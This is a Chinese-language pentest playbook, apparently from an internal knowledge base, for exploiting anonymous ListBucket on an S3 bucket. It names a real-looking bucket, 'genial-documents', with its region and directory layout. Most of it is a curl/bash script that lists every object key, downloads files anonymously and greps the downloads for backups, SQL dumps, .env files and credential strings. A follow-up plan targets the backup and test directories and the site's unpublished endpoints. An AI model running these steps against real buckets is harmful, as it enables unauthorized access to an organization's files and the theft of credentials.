# S3 桶匿名 ListBucket（v2 + legacy 双开）：全量清单 + 顶层前缀一次枚举

## 目标形态（已脱敏）
- 桶端点：`https://s3.amazonaws.com/<bucket>/`（path-style）或 `https://<bucket>.s3.<region>.amazonaws.com/`
- 根因：bucket policy / ACL 把 `s3:ListBucket` 授予匿名（`Principal: *` 或 AllUsers）
- 影响：**无需任何 AWS 凭据**即可完整清点对象名；本例 21 个顶层前缀一发拿全，加对象匿名可读 ⇒ 清单 + 内容
- 本例坐标：桶名 `genial-documents`，region `us-east-1`，21 个顶层前缀（图片/IPO/RF/RV/balancos/banco-genial/…/relatorios/seguros/test/treinamento-proof/），内容为公开营销/产品/基金文档，无客户级目录 ⇒ info-leak **low**

## 复现（零凭据，curl 必须 --noproxy '*'）

```bash
B=https://s3.amazonaws.com/<bucket>
S3B=https://<bucket>.s3.<region>.amazonaws.com

# 1) 定性：匿名 ListObjectsV2，一次 1000 条 + 续页 token
curl -sS --noproxy '*' -D hdr.txt -o list.xml \
  -w '%{http_code} %{size_download} %{content_type}\n' "$B/?list-type=2&max-keys=1000"
head -c 300 list.xml
# 期望：200 / application/xml / 239741B
# 头：Server: AmazonS3  X-Amz-Bucket-Region: us-east-1
# <ListBucketResult xmlns="http://s3.amazonaws.com/doc/2006-03-01/"><Name><bucket></Name>
#   <Prefix></Prefix><NextContinuationToken>...</NextContinuationToken>
#   <KeyCount>1000</KeyCount><MaxKeys>1000</MaxKeys><IsTruncated>true</IsTruncated>
#   <Contents><Key>Genial-images/</Key>...

# 2) 一次穷尽顶层前缀：delimiter=/ （本类最高性价比的一发）
curl -sS --noproxy '*' -o pref.xml "$B/?list-type=2&delimiter=%2F&max-keys=1000"
grep -o '<Prefix>[^<]*' pref.xml | sed 's/<Prefix>//'
grep -o '<KeyCount>[0-9]*' pref.xml
grep -o '<IsTruncated>[a-z]*' pref.xml
# 期望：KeyCount=21、IsTruncated=false、21 个 CommonPrefixes
#   Genial-images/ IPO/ RF/ RV/ balancos/ banco-genial/ carteiras-recomendadas/
#   conta-digital/ demonstrativos-financeiros/ genial-educacao/ genial-gestao/
#   gestores/ institucional/ investimentos/ legislacao-e-regras/ plataformas/
#   plural/ relatorios/ seguros/ test/ treinamento-proof/

# 3) 全量翻页（v2）
T=""
while :; do
  curl -sS --noproxy '*' -o pg.xml \
    "$B/?list-type=2&max-keys=1000${T:+\&continuation-token=$T}"
  grep -o '<Key>[^<]*' pg.xml | sed 's/<Key>//' >> keys.txt
  T=$(grep -o '<NextContinuationToken>[^<]*' pg.xml | sed 's/.*>//' | head -1)
  grep -q '<IsTruncated>true' pg.xml || break
  sleep 3
done
sort -u keys.txt | wc -l
cut -d/ -f1 keys.txt | sort | uniq -c | sort -rn

# 4) legacy ListBucket 交叉验证（排除只是 v2 参数写错）
curl -sS --noproxy '*' -o v1.xml "$B/?max-keys=1000"
# 期望：200 / 241621B / <Marker></Marker><MaxKeys>1000</MaxKeys><IsTruncated>true</IsTruncated>
# 说明：v1 与 v2 同时匿名可用 ⇒ 桶策略整桶放开

# 5) 前缀内钻取（某个前缀下有多少对象、命名规律）
curl -sS --noproxy '*' -o rf.xml "$B/?list-type=2&prefix=RF/Termo/&max-keys=1000"
grep -o '<Key>[^<]*' rf.xml | sed 's/<Key>//'

# 6) 对象可读性对照（决定"仅清单"还是"清单+正文"）
curl -sS --noproxy '*' -o t.pdf \
  -w '%{http_code} %{size_download} %{content_type}\n' \
  "$S3B/seguros/termos/CG_AP_ASSIST_v2.pdf"
head -c 8 t.pdf    # %PDF-1.7 ⇒ 200 / 1199546B / application/pdf

# 7) 从清单挑高价值对象（别只看图）
grep -aiE 'bkp|backup|old|\.zip$|\.sql$|\.csv$|\.xlsx$|\.env$|\.json$|relatorio|test|interno|privado' keys.txt

# 8) 下载物必查凭据（没有就明确写"无"）
grep -aErl 'AKIA|aws_access_key|aws_secret|client_secret|api_?key|senha|password|token' dl/ | head
```

## 判据表
| 现象 | 结论 | 定级 |
|---|---|---|
| `/?list-type=2&max-keys=...` → 200 `<ListBucketResult>` | 匿名 ListBucket 成立，全量 key 名泄露 | ≥ low |
| 200 但正文 HTML / 代理特征 | 没加 `--noproxy '*'` 或前置改写 → 误报 | — |
| delimiter=/ 一次返回全部前缀且 IsTruncated=false | 根目录完全暴露，等于拿到攻击面地图 | low~medium |
| legacy `?max-keys=` 也 200 | v1/v2 双开，桶策略错误而非参数问题 | 维持 |
| 抽样对象 GET 全 200 | 升级 AllUsers READ（参考 kb 1324） | high |
| 出现 cliente/cpf/contrato/kyc/pix 目录 | 可能含客户 PII，进对象级深挖 | medium~high |
| 仅公开营销/产品/基金文档 | 按信息泄露报，**不要**写作客户数据泄露 | low |

## 泄露了什么、没泄露什么（本例）
- **泄露**：全量对象名清单；21 个顶层目录结构；未在前端引用的 `relatorios/relatorios.zip`、`test/`、备份副本 `bkp/BKP-OLD`、`.pdf2` 等遗留对象路径；对象可匿名直接取回正文（PDF 200/1.2MB）。
- **未泄露**：21 个顶层前缀与抽样 2000 条 key 中均无 `cliente/cpf/contrato/assinatura` 类客户目录；未取到客户姓名/CPF/合同号。
- 结论：情报价值 > 数据价值，定 **low**；但清单本身是后续打点地图（备份、测试目录、旧版本文件）。

## 失败与常见误判
- 200 回 HTML、带 `cf-`/代理头 ⇒ 出口被改写，务必 `--noproxy '*'` + `--http1.1` 重试。
- `list-type=2` 403 而对象 200 ⇒ 策略只给 GetObject，转 kb id 504 的对象级矩阵；不要下"桶可列举"的结论。
- 列举有 key / GET 404 ⇒ 删除标记或大小写差异。
- 桶跨区：以响应头 `X-Amz-Bucket-Region` 为准；path-style 请求会自动路由。
- 只读结论不要外推可写：需发 PUT 探针并回滚（kb id 293）。
- 大桶翻页必须限速（≥3s）+ 只在 `IsTruncated=true` 时续；否则易被边缘限流。

## 后续动作
1. 用顶层前缀清单直接规划目录级遍历：优先 `test/`、`bkp|backup|old`、`*.zip`、`*.xlsx`、`*.sql`。
2. 把查到的 key 路径回灌到目标站点：这些文件名常与前端未公开接口/报表服务一一对应（`relatorios/*.zip` → 报表导出接口）。
3. 若对象可读，对下载物做一次凭据 grep；无命中就明确写"无"，避免夸大。